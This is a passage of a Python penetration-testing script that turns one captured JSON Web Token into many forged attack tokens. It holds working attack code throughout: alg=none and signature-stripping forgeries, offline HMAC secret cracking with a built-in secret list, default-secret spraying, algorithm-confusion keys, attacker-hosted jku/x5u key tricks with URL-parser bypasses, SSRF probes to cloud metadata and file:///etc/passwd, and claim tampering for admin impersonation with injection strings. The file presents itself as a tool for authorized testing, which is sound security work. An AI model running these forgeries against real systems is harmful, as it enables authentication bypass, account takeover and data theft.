#!/usr/bin/env python3
"""
jwt_payloads.py - turn one captured JWT into every common attack variant.

For authorized penetration tests only.

Writes to --outdir (default ./jwt_out):
  payloads.txt    one token per line, same order as the ids (Burp Intruder / ffuf / Turbo Intruder)
  payloads.json   id, category, test, signing key, token
  attacker/       attacker key pair, jwks.json and cert.pem to host for jku / x5u tests

stdlib only, except jwk/jku/x5u/x5c and public-key format variants, which need
the 'cryptography' package (pip install cryptography).

Typical flow:
  1. python jwt_payloads.py <JWT> --impersonate admin
     -> fire payloads.txt through Intruder, note which ids are accepted
  2. once a bypass works, re-run with --forge <method> to get every claim
     variant signed with that method, e.g.
       --forge none
       --forge secret --secret "secret1"
       --forge secret --secret-file public.pem      (alg confusion key that worked)
       --forge secret --secret "" --header kid=../../../../../../dev/null
       --forge jwk | --forge jku --attacker-url https://HOST/jwks.json
"""
import argparse
import base64
import copy
import datetime
import hashlib
import hmac
import json
import os
import re
import sys
import time
from urllib.parse import urlparse

try:
    from cryptography import x509
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import ec, padding, rsa
    from cryptography.hazmat.primitives.asymmetric import utils as asym_utils
    from cryptography.x509.oid import NameOID
    HAVE_CRYPTO = True
except ImportError:  # pragma: no cover
    HAVE_CRYPTO = False

ATTACKER_KID = "jwt-pt-attacker"
SQLI_KEY = b"pwned"
TRAV = "../../../../../../../../.."

# --------------------------------------------------------------------------- encoding


def b64u(data):
    if isinstance(data, str):
        data = data.encode()
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def b64u_dec(s):
    s = s.strip()
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def jdump(obj):
    return json.dumps(obj, separators=(",", ":"))


def seg(part):
    """dict -> compact JSON -> b64url. str -> treated as raw JSON text (for duplicate keys etc.)."""
    return b64u(part if isinstance(part, str) else jdump(part))


def i2b(i, length=None):
    length = length or max(1, (i.bit_length() + 7) // 8)
    return i.to_bytes(length, "big")


HASHLIB = {"256": hashlib.sha256, "384": hashlib.sha384, "512": hashlib.sha512}

# --------------------------------------------------------------------------- signing


def sign_hs(signing_input, key, alg):
    return b64u(hmac.new(key, signing_input.encode(), HASHLIB[alg[2:]]).digest())


def sign_asym(signing_input, priv, alg):
    h = {"256": hashes.SHA256(), "384": hashes.SHA384(), "512": hashes.SHA512()}[alg[2:]]
    data = signing_input.encode()
    if alg.startswith("RS"):
        return b64u(priv.sign(data, padding.PKCS1v15(), h))
    if alg.startswith("PS"):
        return b64u(priv.sign(data, padding.PSS(mgf=padding.MGF1(h), salt_length=h.digest_size), h))
    if alg.startswith("ES"):
        r, s = asym_utils.decode_dss_signature(priv.sign(data, ec.ECDSA(h)))
        n = (priv.curve.key_size + 7) // 8
        return b64u(i2b(r, n) + i2b(s, n))
    raise ValueError(alg)


def forge(header, payload, key=None, alg=None):
    """header/payload: dict or raw JSON str. key: None (empty sig), bytes (HMAC) or private key."""
    si = f"{seg(header)}.{seg(payload)}"
    if alg is None and isinstance(header, dict):
        alg = header.get("alg")
    if key is None:
        return si + "."
    if isinstance(key, (bytes, bytearray)):
        return si + "." + sign_hs(si, bytes(key), alg)
    return si + "." + sign_asym(si, key, alg)


def kd(k):
    """Short printable description of a signing key."""
    if isinstance(k, (bytes, bytearray)):
        s = repr(bytes(k))[2:-1]
        return "'" + (s if len(s) <= 40 else s[:37] + "...") + "'"
    return str(k)


# --------------------------------------------------------------------------- collector


class Payloads:
    def __init__(self):
        self.items = []
        self._seen = set()

    def add(self, category, test, token, key="-"):
        if token in self._seen:
            return
        self._seen.add(token)
        self.items.append({"id": len(self.items) + 1, "category": category,
                           "test": test, "signing_key": key, "token": token})


def hdr(base, upd=None, drop=()):
    h = copy.deepcopy(base)
    for k in drop:
        h.pop(k, None)
    h.update(upd or {})
    return h


KEY_HEADERS = ("jku", "x5u", "x5c", "x5t", "x5t#S256", "jwk")

# --------------------------------------------------------------------------- claims

ROLE_KEYS = {"role", "roles", "user_role", "userrole", "group", "groups", "scope", "scopes", "scp",
             "permissions", "perms", "authorities", "authority", "access_level", "accesslevel",
             "privileges", "privilege", "rights"}
SCOPE_KEYS = {"scope", "scopes", "scp"}
ADMIN_FLAG_KEYS = {"admin", "isadmin", "is_admin", "superuser", "is_superuser", "issuperuser",
                   "is_staff", "isstaff", "staff", "root", "isroot", "is_root", "sudo", "elevated",
                   "privileged", "is_privileged"}
ID_KEYS = {"sub", "user", "username", "user_name", "preferred_username", "login", "email", "upn",
           "unique_name", "uid", "user_id", "userid", "id", "account", "account_id", "accountid",
           "nameid", "oid"}


def elevate(key, val):
    lk = key.lower()
    if lk in ADMIN_FLAG_KEYS:
        if isinstance(val, bool):
            return True
        if isinstance(val, int):
            return 1
        if isinstance(val, str):
            return "true"
        return True
    if lk in ROLE_KEYS:
        if isinstance(val, list):
            return ["admin"] + [x for x in val if x != "admin"]
        if isinstance(val, str):
            return (val + " admin").strip() if lk in SCOPE_KEYS else "admin"
    return val


def tamper(payload, overrides, drops, impersonate):
    """Payload used by every 'forged' attack token."""
    p = copy.deepcopy(payload)
    changes = []
    auto = not overrides and impersonate is None
    if isinstance(p.get("exp"), (int, float)) and not isinstance(p.get("exp"), bool):
        p["exp"] = int(time.time()) + 10 * 365 * 86400
        changes.append("exp=+10y")
    for k in list(p):
        lk = k.lower()
        if impersonate is not None and lk in ID_KEYS:
            p[k] = impersonate
            changes.append(f"{k}={impersonate!r}")
        elif auto and (lk in ROLE_KEYS or lk in ADMIN_FLAG_KEYS):
            nv = elevate(k, p[k])
            if nv != p[k]:
                p[k] = nv
                changes.append(f"{k}={nv!r}")
    for k, v in overrides.items():
        p[k] = v
        changes.append(f"{k}={v!r}")
    for k in drops:
        if k in p:
            del p[k]
            changes.append(f"-{k}")
    if not changes:
        p["jwtpt"] = 1
        changes.append("canary claim jwtpt=1 added")
    return p, changes


def raw_obj(pairs):
    """JSON object text from (key, raw JSON value) pairs; allows duplicate keys."""
    return "{" + ",".join(f"{jdump(k)}:{v}" for k, v in pairs) + "}"


def raw_with(base, key, raw_value, first=False):
    """Raw JSON text of `base` plus "key": raw_value, appended (or prepended). Keeps duplicates."""
    s = jdump(base)
    kv = f"{jdump(key)}:{raw_value}"
    sep = "," if base else ""
    return ("{" + kv + sep + s[1:]) if first else (s[:-1] + sep + kv + "}")


def claim_variants(base, overrides, impersonate):
    now = int(time.time())
    out = []

    def mod(desc, fn):
        p = copy.deepcopy(base)
        fn(p)
        out.append((desc, p))

    def setk(k, v):
        return lambda p: p.__setitem__(k, v)

    def delk(k):
        return lambda p: p.pop(k, None)

    # time claims
    mod("exp +10 years", setk("exp", now + 315360000))
    if "exp" in base:
        mod("exp removed", delk("exp"))
    mod("exp in the past (CONTROL: must be rejected)", setk("exp", now - 3600))
    mod("exp = 0 (falsy -> check skipped?)", setk("exp", 0))
    mod("exp = null", setk("exp", None))
    mod("exp as string", setk("exp", str(now + 315360000)))
    mod("exp as float", setk("exp", float(now + 315360000)))
    mod("exp huge int (overflow)", setk("exp", 99999999999999999999))
    mod("exp negative", setk("exp", -1))
    mod("nbf in the future (CONTROL: must be rejected)", setk("nbf", now + 86400))
    if "nbf" in base:
        mod("nbf removed", delk("nbf"))
    mod("iat in the future", setk("iat", now + 86400))
    if "iat" in base:
        mod("iat removed", delk("iat"))

    # issuer / audience / id
    if "iss" in base:
        mod("iss removed", delk("iss"))
        if isinstance(base["iss"], str):
            mod("iss + trailing slash", setk("iss", base["iss"] + "/"))
            mod("iss upper-case", setk("iss", base["iss"].upper()))
    mod("iss foreign", setk("iss", "https://attacker.example"))
    if "aud" in base:
        mod("aud removed", delk("aud"))
        if isinstance(base["aud"], str):
            mod("aud as array [orig, other]", setk("aud", [base["aud"], "other-service"]))
    mod("aud = [] (CVE-2020-26160 jwt-go)", setk("aud", []))
    mod("aud = [\"\"]", setk("aud", [""]))
    mod("aud = other service", setk("aud", "other-service"))
    if "jti" in base:
        mod("jti removed", delk("jti"))
    for k in ("typ", "token_type", "token_use"):
        if k in base and isinstance(base[k], str):
            for v in ("access", "id", "refresh", "Bearer", "at+jwt"):
                if v != base[k]:
                    mod(f"{k} = {v!r} (token type confusion)", setk(k, v))

    # privilege claims present in the token
    for k, v in base.items():
        lk = k.lower()
        if lk in ADMIN_FLAG_KEYS:
            for nv in (True, "true", 1, "1", "yes"):
                mod(f"{k} = {nv!r}", setk(k, nv))
        elif lk in ROLE_KEYS:
            vals = ["admin", "Admin", "ADMIN", "administrator", "superadmin", "root", "*",
                    ["admin"], ["admin", "user"]]
            if lk in SCOPE_KEYS and isinstance(v, str):
                vals += [v + " admin", "*", "admin:*", "openid profile email admin"]
            for nv in vals:
                mod(f"{k} = {nv!r}", setk(k, nv))
    mod("common admin claims added/overwritten",
        lambda p: p.update({"role": "admin", "roles": ["admin"], "admin": True, "isAdmin": True,
                            "is_admin": True, "groups": ["admin"], "scope": "admin"}))

    # identity claims
    for k, v in base.items():
        if k.lower() not in ID_KEYS:
            continue
        if impersonate is not None:
            mod(f"{k} -> {impersonate!r}", setk(k, impersonate))
        num = v if isinstance(v, int) and not isinstance(v, bool) else (
            int(v) if isinstance(v, str) and v.isdigit() else None)
        if num is not None:
            for nv in (0, 1, -1, str(1), 1.0, [1], num - 1, num + 1, f"{num} OR 1=1", f"{num}'"):
                mod(f"{k} = {nv!r} (type juggling / IDOR)", setk(k, nv))
        elif isinstance(v, str):
            for nv in ("admin", "administrator", "root", "", None, ["admin"], v.upper(), v + " ",
                       v + "\u0000admin", "admin' -- -", "../admin"):
                mod(f"{k} = {nv!r}", setk(k, nv))

    # parser differentials for each user-supplied override
    for k, v in overrides.items():
        raw = jdump(v)
        out.append((f"duplicate {k!r}: override LAST (last-wins parsers)", raw_with(base, k, raw)))
        out.append((f"duplicate {k!r}: override FIRST (first-wins parsers)", raw_with(base, k, raw, first=True)))
        if isinstance(v, str) and v:
            b = {x: y for x, y in base.items() if x != k}
            esc = '"' + "".join(f"\\u{ord(c):04x}" for c in v) + '"'
            out.append((f"{k}: value fully \\u-escaped", raw_with(b, k, esc)))
            esc_key = '"' + "".join(f"\\u{ord(c):04x}" for c in k) + '"'
            out.append((f"{k}: key name \\u-escaped + duplicate", jdump(base)[:-1] + ("," if base else "")
                        + f"{esc_key}:{raw}" + "}"))
            for nv in (v.upper(), v.capitalize(), v + " ", " " + v, v + "\u0000", [v]):
                mod(f"{k} = {nv!r}", setk(k, nv))
    return out


# --------------------------------------------------------------------------- key material


def jwk_to_pub(jwk):
    kty = jwk.get("kty")
    if kty == "RSA":
        return rsa.RSAPublicNumbers(int.from_bytes(b64u_dec(jwk["e"]), "big"),
                                    int.from_bytes(b64u_dec(jwk["n"]), "big")).public_key()
    if kty == "EC":
        curve = {"P-256": ec.SECP256R1(), "P-384": ec.SECP384R1(), "P-521": ec.SECP521R1()}[jwk["crv"]]
        return ec.EllipticCurvePublicNumbers(int.from_bytes(b64u_dec(jwk["x"]), "big"),
                                             int.from_bytes(b64u_dec(jwk["y"]), "big"),
                                             curve).public_key()
    return None


def load_pub(raw):
    t = raw.strip()
    if t.startswith(b"-----BEGIN CERTIFICATE"):
        return x509.load_pem_x509_certificate(t).public_key()
    if t.startswith(b"-----"):
        return serialization.load_pem_public_key(t)
    if t.startswith((b"ssh-", b"ecdsa-")):
        return serialization.load_ssh_public_key(t)
    try:
        return serialization.load_der_public_key(raw)
    except Exception:
        return x509.load_der_x509_certificate(raw).public_key()


def pub_jwk(pub, kid, alg):
    if isinstance(pub, rsa.RSAPublicKey):
        n = pub.public_numbers()
        return {"kty": "RSA", "e": b64u(i2b(n.e)), "n": b64u(i2b(n.n)), "kid": kid, "use": "sig", "alg": alg}
    n = pub.public_numbers()
    size = (pub.curve.key_size + 7) // 8
    crv = {256: "P-256", 384: "P-384", 521: "P-521"}[pub.curve.key_size]
    return {"kty": "EC", "crv": crv, "x": b64u(i2b(n.x, size)), "y": b64u(i2b(n.y, size)),
            "kid": kid, "use": "sig", "alg": alg}


def pub_hmac_variants(pk, label):
    E, F = serialization.Encoding, serialization.PublicFormat
    out = []
    spki = pk.public_bytes(E.PEM, F.SubjectPublicKeyInfo)
    out += [(f"{label} PEM 'BEGIN PUBLIC KEY' + \\n", spki),
            (f"{label} PEM 'BEGIN PUBLIC KEY' no trailing \\n", spki.rstrip(b"\n")),
            (f"{label} PEM 'BEGIN PUBLIC KEY' CRLF", spki.replace(b"\n", b"\r\n")),
            (f"{label} PEM body only (no BEGIN/END, no newlines)",
             b"".join(spki.strip().split(b"\n")[1:-1]))]
    if isinstance(pk, rsa.RSAPublicKey):
        pk1 = pk.public_bytes(E.PEM, F.PKCS1)
        out += [(f"{label} PEM 'BEGIN RSA PUBLIC KEY' (PKCS1; CVE-2017-11424, CVE-2023-48223)", pk1),
                (f"{label} PEM PKCS1 no trailing \\n", pk1.rstrip(b"\n"))]
    out.append((f"{label} DER SubjectPublicKeyInfo", pk.public_bytes(E.DER, F.SubjectPublicKeyInfo)))
    if isinstance(pk, rsa.RSAPublicKey):
        out.append((f"{label} DER PKCS1", pk.public_bytes(E.DER, F.PKCS1)))
    try:
        ssh = pk.public_bytes(E.OpenSSH, F.OpenSSH)
        out += [(f"{label} OpenSSH format (PyJWT CVE-2022-29217)", ssh),
                (f"{label} OpenSSH format + \\n", ssh + b"\n")]
    except Exception:
        pass
    jwk = {k: v for k, v in pub_jwk(pk, None, None).items() if k not in ("kid", "use", "alg")}
    out.append((f"{label} JWK JSON (derived)", jdump(jwk).encode()))
    return out


def hmac_key_candidates(path, want_kid):
    """Every byte representation of the server public key a broken HMAC verifier might use."""
    with open(path, "rb") as f:
        raw = f.read()
    text = raw.strip()
    cands = []

    def add(label, b):
        if all(b != c[1] for c in cands):
            cands.append((label, b))

    pubs = []
    if text.startswith(b"{"):
        obj = json.loads(text)
        keys = obj["keys"] if isinstance(obj, dict) and "keys" in obj else [obj]
        sel = [k for k in keys if want_kid and k.get("kid") == want_kid] or keys
        for jwk in sel:
            tag = f"kid={jwk.get('kid')}"
            add(f"{tag} JWK JSON compact", jdump(jwk).encode())
            add(f"{tag} JWK JSON spaced", json.dumps(jwk).encode())
            for c in jwk.get("x5c", [])[:1]:
                body = "\n".join(c[i:i + 64] for i in range(0, len(c), 64))
                add(f"{tag} x5c cert PEM", f"-----BEGIN CERTIFICATE-----\n{body}\n-----END CERTIFICATE-----\n".encode())
            if HAVE_CRYPTO:
                try:
                    pk = jwk_to_pub(jwk)
                    if pk is not None:
                        pubs.append((tag, pk))
                except Exception as e:
                    print(f"[!] cannot load JWK {tag}: {e}")
    else:
        add("file as-is", raw)
        add("file stripped", text)
        add("file stripped + \\n", text + b"\n")
        add("file CRLF", text.replace(b"\r\n", b"\n").replace(b"\n", b"\r\n"))
        if HAVE_CRYPTO:
            try:
                pubs.append(("file", load_pub(raw)))
            except Exception as e:
                print(f"[!] cannot parse public key file with cryptography: {e}")
    for tag, pk in pubs:
        for label, b in pub_hmac_variants(pk, tag):
            add(label, b)
    return cands


def load_or_make_attacker(adir, header):
    os.makedirs(adir, exist_ok=True)

    def load_or(path, gen):
        if os.path.exists(path):
            with open(path, "rb") as f:
                return serialization.load_pem_private_key(f.read(), None)
        k = gen()
        with open(path, "wb") as f:
            f.write(k.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8,
                                    serialization.NoEncryption()))
        return k

    rsa_k = load_or(os.path.join(adir, "attacker_rsa_private.pem"),
                    lambda: rsa.generate_private_key(public_exponent=65537, key_size=2048))
    ec_k = load_or(os.path.join(adir, "attacker_ec_private.pem"),
                   lambda: ec.generate_private_key(ec.SECP256R1()))

    cert_path = os.path.join(adir, "cert.pem")
    cert = None
    if os.path.exists(cert_path):
        with open(cert_path, "rb") as f:
            cert = x509.load_pem_x509_certificate(f.read())
        if cert.public_key().public_numbers() != rsa_k.public_key().public_numbers():
            cert = None
    if cert is None:
        name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, ATTACKER_KID)])
        now = datetime.datetime.now(datetime.timezone.utc)
        cert = (x509.CertificateBuilder().subject_name(name).issuer_name(name)
                .public_key(rsa_k.public_key()).serial_number(x509.random_serial_number())
                .not_valid_before(now - datetime.timedelta(days=1))
                .not_valid_after(now + datetime.timedelta(days=825))
                .sign(rsa_k, hashes.SHA256()))
        with open(cert_path, "wb") as f:
            f.write(cert.public_bytes(serialization.Encoding.PEM))
    der = cert.public_bytes(serialization.Encoding.DER)

    rsa_jwk = pub_jwk(rsa_k.public_key(), ATTACKER_KID, "RS256")
    ec_jwk = pub_jwk(ec_k.public_key(), ATTACKER_KID + "-ec", "ES256")
    x5c = [base64.b64encode(der).decode()]
    keys = [dict(rsa_jwk, x5c=x5c)]
    okid = header.get("kid")
    if isinstance(okid, str) and okid and okid != ATTACKER_KID:
        keys.append(dict(rsa_jwk, kid=okid, x5c=x5c))
    keys.append(ec_jwk)
    with open(os.path.join(adir, "jwks.json"), "w") as f:
        json.dump({"keys": keys}, f, indent=2)
    with open(os.path.join(adir, "README.txt"), "w") as f:
        f.write("Host jwks.json at the URL given with --attacker-url (Content-Type: application/json).\n"
                "Host cert.pem at --x5u-url (default: same folder as jwks.json).\n"
                "Keys are reused across runs, so hosted files stay valid. Delete this folder to rotate.\n")
    return {"rsa": rsa_k, "ec": ec_k, "rsa_jwk": rsa_jwk, "ec_jwk": ec_jwk, "x5c": x5c,
            "x5t256": b64u(hashlib.sha256(der).digest()), "x5t": b64u(hashlib.sha1(der).digest())}


# --------------------------------------------------------------------------- URL bypasses


def url_variants(url, trusted, open_redirect):
    u = urlparse(url)
    sch, ah, path = u.scheme or "https", u.netloc, u.path or "/jwks.json"
    out = [("attacker URL", url)]
    if trusted:
        T = trusted
        out += [
            ("userinfo: trusted@attacker", f"{sch}://{T}@{ah}{path}"),
            ("userinfo+port: trusted:443@attacker", f"{sch}://{T}:443@{ah}{path}"),
            ("backslash: trusted\\@attacker (WHATWG vs RFC parser)", f"{sch}://{T}\\@{ah}{path}"),
            ("backslash: attacker\\@trusted (WHATWG vs RFC parser)", f"{sch}://{ah}\\@{T}{path}"),
            ("fragment-userinfo: attacker#@trusted", f"{sch}://{ah}{path}#@{T}"),
            ("query-userinfo: attacker?@trusted", f"{sch}://{ah}{path}?@{T}"),
            ("fragment suffix: attacker#trusted", f"{sch}://{ah}{path}#{T}"),
            ("trusted in path: attacker/trusted/", f"{sch}://{ah}/{T}{path}"),
            ("encoded '@': trusted%40attacker", f"{sch}://{T}%40{ah}{path}"),
            ("encoded '#': attacker%23.trusted", f"{sch}://{ah}%23.{T}{path}"),
            ("trusted as subdomain of attacker (needs wildcard DNS)", f"{sch}://{T}.{ah}{path}"),
            ("suffix match w/o dot: evil<trusted> (register it)", f"{sch}://evil{T}{path}"),
        ]
        if open_redirect:
            out.append(("open redirect on trusted host", open_redirect.replace("{url}", url)))
    if sch == "https":
        out.append(("scheme downgrade http://", f"http://{ah}{path}"))
    out.append(("protocol-relative //attacker", f"//{ah}{path}"))
    return out


def ssrf_probes(collab, what):
    out = []
    if collab:
        out += [(f"SSRF probe -> collaborator (http)", f"http://{collab}/{what}"),
                (f"SSRF probe -> collaborator (https)", f"https://{collab}/{what}")]
    out += [("SSRF probe -> 127.0.0.1 (watch errors/timing)", "http://127.0.0.1/"),
            ("SSRF probe -> cloud metadata (watch errors/timing)", "http://169.254.169.254/latest/meta-data/"),
            ("LFI probe -> file:// (watch errors)", "file:///etc/passwd")]
    return out


# --------------------------------------------------------------------------- recon

BUILTIN_SECRETS = [
    "", "secret", "Secret", "SECRET", "secretkey", "secret_key", "secret-key", "SecretKey", "secret123",
    "your-256-bit-secret", "your-384-bit-secret", "your-512-bit-secret",
    "a-string-secret-at-least-256-bits-long",
    "jwt", "JWT", "jwtsecret", "jwt_secret", "jwt-secret", "JWT_SECRET", "jwtSecret", "jwtkey", "jwt_key",
    "key", "mykey", "my_key", "privatekey", "private", "signingkey", "signing_key", "hmac", "hmacsecret",
    "mysecret", "my_secret", "my-secret", "mysecretkey", "supersecret", "super_secret", "super-secret",
    "supersecretkey", "topsecret", "s3cr3t", "s3cret", "shhhhh", "shhhhhared-secret", "keyboard cat",
    "password", "Password", "password123", "P@ssw0rd", "passw0rd", "admin", "administrator", "root",
    "123456", "12345678", "1234567890", "qwerty", "letmein", "changeme", "change_me", "changeit",
    "default", "test", "testing", "test123", "dev", "development", "prod", "production", "staging",
    "token", "auth", "authentication", "access", "app", "appsecret", "app_secret", "application",
    "undefined", "null", "None", "nil", "false", "0",
    "notasecret", "ThisIsMySecretKey", "thisismysecretkey", "this-is-my-secret",
    "09d25e094faa6ca2556c818166b7a9563b93f7099f6f0f4caa6cf63b88e8d3e7",
]
SPRAY_SECRETS = [b"", b"secret", b"your-256-bit-secret", b"a-string-secret-at-least-256-bits-long",
                 b"undefined", b"null", b"None", b"changeme", b"password", b"jwt_secret"]


def recon(header, payload, s64):
    print("[*] header :", jdump(header))
    print("[*] payload:", jdump(payload))
    notes = []
    for k in ("kid", "jku", "x5u", "jwk", "x5c", "cty", "crit", "b64", "zip"):
        if k in header:
            notes.append(f"header carries '{k}': run the {k} tests early")
    exp, iat = payload.get("exp"), payload.get("iat")
    if exp is None:
        notes.append("no exp claim: token never expires")
    elif isinstance(exp, (int, float)) and isinstance(iat, (int, float)) and exp - iat > 86400:
        notes.append(f"lifetime exp-iat = {(exp - iat) / 3600:.1f} h (long-lived)")
    if isinstance(exp, (int, float)) and exp < time.time():
        notes.append("token is already EXPIRED: get a fresh one or every test will look 'rejected'")
    if "aud" not in payload:
        notes.append("no aud: try replaying this token against other services of the same issuer")
    if "jti" not in payload:
        notes.append("no jti: no per-token revocation id; test logout / password-change invalidation")
    sens = [k for k in payload if re.search(r"pass|pwd|secret|ssn|card|cvv|iban|api_?key|private|otp|\bpin\b",
                                            k, re.I)]
    if sens:
        notes.append(f"claims that may hold sensitive data (payload is only base64): {sens}")
    if not s64:
        notes.append("token already has an EMPTY signature")
    for n in notes:
        print("[i]", n)


def crack(h64, p64, s64, alg, wordlist):
    si = f"{h64}.{p64}".encode()
    try:
        target = b64u_dec(s64)
    except Exception:
        return None, 0
    hf = HASHLIB[alg[2:]]

    def words():
        for w in BUILTIN_SECRETS:
            yield w.encode()
        if wordlist:
            with open(wordlist, "rb") as f:
                for line in f:
                    yield line.rstrip(b"\r\n")

    n = 0
    for w in words():
        n += 1
        if hmac.compare_digest(hmac.new(w, si, hf).digest(), target):
            return w, n
    return None, n


# --------------------------------------------------------------------------- main


def parse_kv(items, what):
    out = {}
    for it in items or []:
        if "=" not in it:
            sys.exit(f"[-] --{what} expects key=value, got {it!r}")
        k, v = it.split("=", 1)
        try:
            out[k] = json.loads(v)
        except ValueError:
            out[k] = v
    return out


def main():
    if hasattr(sys.stdout, "reconfigure"):
        sys.stdout.reconfigure(errors="backslashreplace")
    ap = argparse.ArgumentParser(description="Generate JWT attack payloads from one captured token.",
                                 formatter_class=argparse.RawDescriptionHelpFormatter, epilog=__doc__)
    ap.add_argument("token", help="captured JWT (a leading 'Bearer ' is stripped)")
    ap.add_argument("--claim", action="append", metavar="K=V",
                    help="claim to set in forged tokens; V parsed as JSON if possible (role=admin, admin=true, uid=1)")
    ap.add_argument("--drop", action="append", default=[], metavar="K", help="claim to remove in forged tokens")
    ap.add_argument("--impersonate", metavar="VALUE",
                    help="set every identity claim present (sub, email, username, uid...) to VALUE")
    ap.add_argument("--pubkey", metavar="FILE",
                    help="server public key: PEM, DER, cert, OpenSSH, JWK or JWKS (enables alg confusion)")
    ap.add_argument("--attacker-url", metavar="URL", help="where you host attacker/jwks.json (enables jku)")
    ap.add_argument("--x5u-url", metavar="URL", help="where you host attacker/cert.pem (default: next to jwks.json)")
    ap.add_argument("--trusted", metavar="HOST", help="host the server trusts for jku/x5u (default: from jku/x5u/iss)")
    ap.add_argument("--open-redirect", metavar="URL",
                    help="open redirect on the trusted host, {url} = target, e.g. https://T/out?u={url}")
    ap.add_argument("--collab", metavar="HOST", help="OAST host (Burp Collaborator / interactsh) for SSRF & cmdi")
    ap.add_argument("--wordlist", metavar="FILE", help="extra secrets for offline HMAC cracking")
    ap.add_argument("--secret", help="known HMAC secret (skips cracking)")
    ap.add_argument("--secret-file", metavar="FILE", help="HMAC secret as exact file bytes (e.g. the PEM that worked)")
    ap.add_argument("--forge", default="auto",
                    choices=["auto", "keep-sig", "strip-sig", "none", "secret", "jwk", "jku"],
                    help="how to sign claim variants (auto = secret if known, else keep-sig)")
    ap.add_argument("--none-alg", default="none", help="alg spelling for --forge none (e.g. NoNe)")
    ap.add_argument("--header", action="append", metavar="K=V", help="extra header field for --forge tokens")
    ap.add_argument("--only", help="comma list of category prefixes to keep (e.g. alg-none,kid)")
    ap.add_argument("-o", "--outdir", default="jwt_out")
    ap.add_argument("-q", "--quiet", action="store_true", help="do not print the payload table")
    args = ap.parse_args()

    token = args.token.strip()
    if token.lower().startswith("bearer "):
        token = token[7:].strip()
    parts = token.split(".")
    if len(parts) == 5:
        sys.exit("[-] JWE (5 segments). This tool targets JWS; see the JWE section of the cheat sheet.")
    if len(parts) != 3:
        sys.exit("[-] Not a compact JWS (need 3 dot-separated segments).")
    h64, p64, s64 = parts
    try:
        header = json.loads(b64u_dec(h64))
        payload = json.loads(b64u_dec(p64))
    except Exception as e:
        sys.exit(f"[-] Cannot decode token: {e}")
    if not isinstance(header, dict) or not isinstance(payload, dict):
        sys.exit("[-] Header or payload is not a JSON object.")

    os.makedirs(args.outdir, exist_ok=True)
    recon(header, payload, s64)

    orig_alg = str(header.get("alg", ""))
    bits = orig_alg[2:] if orig_alg[2:] in HASHLIB else "256"
    hs_alg = "HS" + bits
    overrides = parse_kv(args.claim, "claim")
    extra_hdr = parse_kv(args.header, "header")
    tp, changes = tamper(payload, overrides, args.drop, args.impersonate)
    tps = seg(tp)
    print(f"[*] forged tokens carry: {', '.join(changes)}")

    P = Payloads()
    skipped = []
    clean = hdr(header, drop=KEY_HEADERS)  # original header without key-location headers

    # ---- baseline -------------------------------------------------------------
    P.add("baseline", "original token (CONTROL: must be accepted)", token)
    if len(s64) > 12:
        flip = s64[:10] + ("A" if s64[10] != "A" else "B") + s64[11:]
        P.add("baseline", "original claims, corrupted signature (must be rejected)", f"{h64}.{p64}.{flip}")

    # ---- signature verification ----------------------------------------------
    P.add("signature", "tampered claims, original signature kept (decode() without verify)", f"{h64}.{tps}.{s64}")
    P.add("signature", "original claims, signature removed, trailing dot", f"{h64}.{p64}.")
    P.add("signature", "original claims, no signature segment at all", f"{h64}.{p64}")
    P.add("signature", "tampered claims, empty signature (CVE-2020-28042 ServiceStack)", f"{h64}.{tps}.")
    P.add("signature", "tampered claims, no signature segment", f"{h64}.{tps}")
    P.add("signature", "tampered claims, garbage signature 'AAAA'", f"{h64}.{tps}.AAAA")
    P.add("signature", "tampered claims, signature not base64 '!!!'", f"{h64}.{tps}.!!!")

    # ---- alg none -------------------------------------------------------------
    for i in range(16):
        alg = "".join(c.upper() if i >> n & 1 else c for n, c in enumerate("none"))
        P.add("alg-none", f"alg={alg!r}, empty signature", forge(hdr(clean, {"alg": alg}), tp))
    nh = hdr(clean, {"alg": "none"})
    P.add("alg-none", "alg='none', original signature kept", f"{seg(nh)}.{tps}.{s64}")
    P.add("alg-none", "alg='none', no trailing dot", f"{seg(nh)}.{tps}")
    for label, val in (("alg removed", None), ("alg=null", "null"), ("alg=''", '""'), ("alg='none ' (space)", '"none "'),
                       ("alg=['none']", '["none"]'), ("alg=false", "false"), ("alg=0", "0")):
        h = hdr(clean, drop=("alg",))
        raw = jdump(h) if val is None else raw_with(h, "alg", val)
        P.add("alg-none", f"{label}, empty signature", f"{seg(raw)}.{tps}.")
    rest = [(k, jdump(v)) for k, v in clean.items() if k != "alg"]
    P.add("alg-none", f"duplicate alg: {orig_alg} then none (last-wins parsers)",
          f"{seg(raw_obj([('alg', jdump(orig_alg))] + rest + [('alg', jdump('none'))]))}.{tps}.")
    P.add("alg-none", f"duplicate alg: none then {orig_alg} (first-wins parsers)",
          f"{seg(raw_obj([('alg', jdump('none'))] + rest + [('alg', jdump(orig_alg))]))}.{tps}.")
    P.add("alg-none", "alg='none', typ removed", forge(hdr(clean, {"alg": "none"}, drop=("typ",)), tp))

    # ---- HMAC secrets -----------------------------------------------------------
    known_secret = None
    if args.secret is not None:
        known_secret = args.secret.encode()
    elif args.secret_file:
        with open(args.secret_file, "rb") as f:
            known_secret = f.read()
    if known_secret is None and orig_alg in ("HS256", "HS384", "HS512"):
        w, n = crack(h64, p64, s64, orig_alg, args.wordlist)
        if w is not None:
            known_secret = w
            print(f"[+] HMAC SECRET CRACKED after {n} tries: {kd(w)}  (finding: weak signing secret)")
        else:
            print(f"[-] secret not in {n} candidates. Go bigger offline:"
                  f" hashcat -a 0 -m 16500 jwt.txt jwt.secrets.list")
    if known_secret is not None:
        for a in sorted({hs_alg, "HS256"}):
            P.add("known-secret", f"tampered claims signed {a} with the known secret",
                  forge(hdr(clean, {"alg": a}), tp, known_secret, a), kd(known_secret))
    # online spray: a verifier with a missing env var / default config can differ from the signer
    for s in SPRAY_SECRETS:
        why = "empty secret (CVE-2019-20933 InfluxDB)" if s == b"" else "default secret"
        P.add("weak-secret", f"{hs_alg}, {why} (verifier misconfig)",
              forge(hdr(clean, {"alg": hs_alg}), tp, s, hs_alg), kd(s))

    # ---- algorithm confusion -------------------------------------------------------
    if args.pubkey:
        cands = hmac_key_candidates(args.pubkey, header.get("kid"))
        algs = [hs_alg] + (["HS256"] if hs_alg != "HS256" else [])
        for label, kb in cands:
            for a in algs:
                P.add("alg-confusion", f"{orig_alg}->{a}, HMAC key = {label}",
